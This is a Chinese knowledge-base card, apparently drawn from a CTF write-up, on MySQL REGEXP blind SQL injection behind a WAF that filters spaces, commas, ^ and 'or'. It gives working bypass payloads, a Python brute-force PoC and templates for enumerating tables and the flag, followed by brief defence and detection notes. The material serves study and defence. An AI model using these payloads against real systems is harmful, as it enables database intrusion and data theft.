---
id: web-generic-sqli-regexp-suffix-blind-comma-or-space-filter-bypass
title: 逗号/空格/or/^ 被过滤时的 REGEXP 后缀盲注：$ 锚点倒序猜字符、GROUP_CONCAT(x SEPARATOR '@') 免逗号、or 被删用 separatoorr 双写与大写 Or
type: scenario
domain: web
path: web/generic/sqli
technique: regexp-suffix-blind-comma-or-space-filter-bypass
tags:
- sqli
- mysql
- blind
- regexp
- waf-bypass
- keyword-filter
- comma-filter
- whitespace-filter
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1312
  verified_at: '2026-12-15T22:34:22+08:00'
  notes: 已对照原文第2节与4张截图核对：Burp Intruder 单字符 fuzz（%20、逗号、#、^、--+、& 等均返回 Sql injection detected!，响应长度分 767/876 两档）已据 03 截图修正卡片'767 字节'表述；过滤 is not/union/sleep/substr/benchmark/substring/and、小写 or 与 +、* 替换为空、^ 被过滤故改 $ 锚点后缀倒序、LENGTH(version())=6 定长、version()regexp '{}$' 脚本、换行代空格、separatoorr 双写还原 separator、大写 Or 连接、GROUP_CONCAT SEPARATOR '@' 免逗号、列名含 $ 元字符时加 . 通配（fl..g 猜 fl$4g）、flag 正文 Fla.{HAh.~YOu.WIn.} 推得 flag{haha~you win!} 均与原文一致。库名 Ctf_sql_bOol_bLInd 为原题数据库名（非赛事名）保留。未验证点：未复跑脚本。原文未给受影响版本区间，不设 affected_versions；无 CVE；无 sources 字段。
url: /docs/web/generic/sqli/web-generic-sqli-regexp-suffix-blind-comma-or-space-filter-bypass/
draft: false
kb_aliases:
- REGEXP $ 后缀盲注
- regexp 倒序盲注
- 正则盲注 $ 锚点
- separatoorr 双写
- group_concat separator 免逗号
- regexp 元字符 $ 猜解
---

## 一句话结论

当 `空格、逗号、^` 被过滤、`sleep/benchmark/substr/substring/and/is not/union` 被拦、且小写 `or`（及 `+`、`*`）会被替换为空时，仍可用 REGEXP 布尔盲注：用 `$` 锚点从串尾倒序逐字符匹配 `... regexp '<后缀>$'`（先 `LENGTH()` 定长）；逗号没了用 `GROUP_CONCAT(列 SEPARATOR '@')` 免逗号（`separator` 里的小写 `or` 被删，需双写 `separatoorr` 还原）、空格用换行符顶替、条件用大写 `Or(...)Or'1'='` 连接。原文据此依次注出 MySQL 版本、库 `Ctf_sql_bOol_bLInd`、表 `fiag@useRs` 与 flag，并踩到 REGEXP 盲注的坑：数据含正则元字符（列名里的 `$`）时 `'{}$'` 模式会失配，需在字符集加 `.` 通配再靠上下文猜。

## 原理

- **REGEXP 布尔 oracle**：`(SELECT 表达式) regexp '模式'` 命中返回 1、否则 0；把子查询包进 `Or(...)Or'1'='` 的布尔表达式，页面固定文案（原文 `You are in`）即代表条件为真。无需回显数据、无需时间延迟。
- **为什么用 `$` 后缀倒序**：`^` 被 WAF 过滤，写不了 `'^a'` 前缀匹配；改用 `$` 锚点匹配串尾 `'a$'`。脚本每轮把已确定后缀 `words` 与候选字符 `j` 拼成 `j+words` 放进 `regexp '{}$'`，命中则 `words = str(j) + words`（在脚本里向前拼接），从末尾向串首逐位还原。正则不含 `^` 时是包含匹配，带 `$` 则是“以该模式结尾”——后缀逐位加长最终锁定整串（知道长度后循环固定次数）。
- **定长**：`11'Or(LENGTH(version())=6)Or'1'='` 先确定长度避免无休止匹配。
- **空格与逗号替代**：`%20` 空格被 WAF 拦 → payload 里用换行符（Python 字符串中的 `\n`，SQL 视为空白）分隔 token（如 `table_name\nseparator\n'@'`）；逗号被过滤 → `GROUP_CONCAT(expr SEPARATOR '@')` 的语法**本身不含逗号**，用 `@` 把多行值合成一个字符串再整体匹配。需要逗号的 `MID`/`SUBSTRING` 尽量不用。
- **`or/+/*` 被替换为空的应对**：WAF 会把小写 `or` 删除，小写 `separator` 里正好含 `or`，会被删成 `separat`；因此写 `separatoorr`（多写一个 `or`）删掉一次后还原为 `separator`。条件连接处脚本直接写大写 `Or(...)Or'1'='`（原文脚本实测未被删除，可生效）。
- **正则元字符坑**：布尔盲注按字符集 `regexp '<j+words>$'` 枚举时，若目标数据本身含正则元字符（原文列名列名含 `$`：`fl$4g`），`$` 在模式里被当成锚点而不是字面量，枚举到该位置时任何字符都不命中（原文只跑出 `4g` 就卡住）。在字符集里加 `.`（REGEXP 中匹配任意单个字符）后，`.` 能跨过元字符位置（原文得到 `fl..g`，结合语义猜出 `fl$4g`）；同理 flag 正文里的 `.`、`~` 等被 `.` 猜出后需靠语义推断（原文 `Fla.{HAh.~YOu.WIn.}` → `flag{haha~you win!}`）。更稳的写法是把已知元字符列入字符集后转义，或 `regexp binary 0x<hex>`。
- **枚举顺序**：`version()` → `database()` → 表（`INFORMATION_SCHEMA.tables WHERE(TABLE_SCHEMA=database())`，`group_concat(table_name\nseparatoorr\n'@')`）→ 列（`INFORMATION_SCHEMA.columns WHERE(table_name='fiag')`）→ 目标列（`SELECT(SELECT(fl$4g)FROM(fiag))regexp'{}$'`）。
- **为什么可行**：布尔盲注只要一位真假；正则匹配天然满足，而过滤只删了更常见的 `and/or/substr/空格/逗号/注释`，没删 `regexp`、`length`、`group_concat`、`information_schema`、换行、大写 `Or` 这些等价写法。

## 触发条件

- MySQL/MariaDB 字符串上下文注入（原文 POST 参数 `id=11'...`），单引号可闭合。
- WAF 拦截 `空格`（`%20`）、`逗号`、`^`、`is not`、`union`、`sleep`、`substr`、`benchmark`、`substring`、`and`，并会把小写 `or`、`+`、`*` 替换为空；但 `regexp`、`LENGTH`、`GROUP_CONCAT`、`INFORMATION_SCHEMA`、换行符、`=`、大写 `Or` 等未被拦。
- 页面有布尔可区分的固定文案（原文真时含 `You are in`）。
- 目标库账号可读 `information_schema`。

## 利用步骤

1. 用 Burp Intruder fuzz 单字符摸清拦截与替换规则（原文图：`%20`、`,`、`;`、`#`、`^`、`--+`、`&` 等单字符 fuzz 均返回 `Sql injection detected!`，响应长度分 767 与 876 两档；`is not/union/sleep/substr/benchmark/substring/and` 被过滤；`or/+/*` 被替换为空）。
2. 定长：`11'Or(LENGTH(version())=6)Or'1'='`，响应含 `You are in` 即长度 6。
3. 后缀爆破版本：`11'Or(SELECT(version()regexp'{}$'))Or'1'='`，`words` 从空串起，每轮试 `j+words`，命中则 `words = j+words` 继续；字符集 `0123456789.`。
4. 同法把 `version()` 换 `database()` 得库名；表/列换成 `SELECT((SELECT(group_concat(table_name\nseparatoorr\n'@'))FROM(INFORMATION_SCHEMA.tables)WHERE(TABLE_SCHEMA=database()))regexp'{}$')`（注意换行代空格、`separatoorr` 双写、大写 `Or` 连接）。
5. 列名含 `$` 等元字符时在字符集加 `.` 通配，跑出 `fl..g` 后人工猜 `fl$4g`；最后 `SELECT(SELECT(fl$4g)FROM(fiag))regexp'{}$'` 注出 flag 正文。

## PoC

```python
import requests

key = "You are in"
words = ""
data = {"id": ""}
word = "0123456789."          # 版本号字符集

for i in range(10):
    for j in word:
        data['id'] = "11'Or(SELECT(version()regexp'{}$'))Or'1'='".format(j + words)
        content = requests.post("http://TARGET/index.php", data=data)
        if key in content.text:
            words = str(j) + words
            print(words)          # 原文结果 5.6..4
```

```sql
-- 表/列枚举模板：换行符当空白、separatoorr 双写还原 separator、大写 Or 连接
11'Or(SELECT((SELECT(group_concat(table_name
separatoorr
'@'))FROM(INFORMATION_SCHEMA.tables)WHERE(TABLE_SCHEMA=database()))regexp'{}$'))Or'1'='
```

原文结果：版本 `5.6..4`、库 `Ctf_sql_bOol_bLInd`、表 `fIAg@useRs`（表 `fiag`、`users`）、列名 `fl$4g`（由 `fl..g` 猜得）、flag `Fla.{HAh.~YOu.WIn.}`（推得 `flag{haha~you win!}`）。

## 变体与关联

- 关联：[[web-generic-sqli-regexp-like-prefix-blind-backslash-escape-hex-login]]（REGEXP/LIKE 前缀 oracle 通用卡，已提到 `^` 被过滤可改 `$` 从串尾匹配；本卡补齐逗号/空格/or/`^` 过滤下完整 payload 构造与正则元字符坑）。
- 关联：[[web-generic-sqli-keyword-double-write-bypass]]（关键字替换为空的双写绕过；本卡 `separatoorr` 是单词内部“就地双写”的用例）。
- 关联：[[web-generic-sqli-login-paren-space-mid-from-for-time-blind]]（空格/逗号过滤的另一解法：括号代空格 + mid from for 时间盲注）。
- 变体：`REGEXP` 换 `RLIKE`/`LIKE` 同理；需大小写敏感加 `binary`；有 `^` 时前缀正序猜、有 `$` 时后缀倒序猜。
- 变体：数据含 `.`/`*`/`?`/`[`/`\` 等元字符同样让 `'{}$'` 失真——字符集加 `.` 后人工修订，或换 `regexp binary 0x<hex>` 十六进制模式。

## 检测与防御

- 防御：参数化查询；WAF 用词法/语义分析而非只拦 `and/or/空格/逗号`，应覆盖 `regexp`、`rlike`、`group_concat`、`information_schema` 与换行等非常规空白；统一错误与响应差异、限速。
- 检测：同一参数高频递增枚举、payload 出现 `regexp` 配 `$` 结尾模式、`group_concat(... separator ...)`、换行穿插 token、`Or` 大写混写，都是自动化 REGEXP 盲注特征。
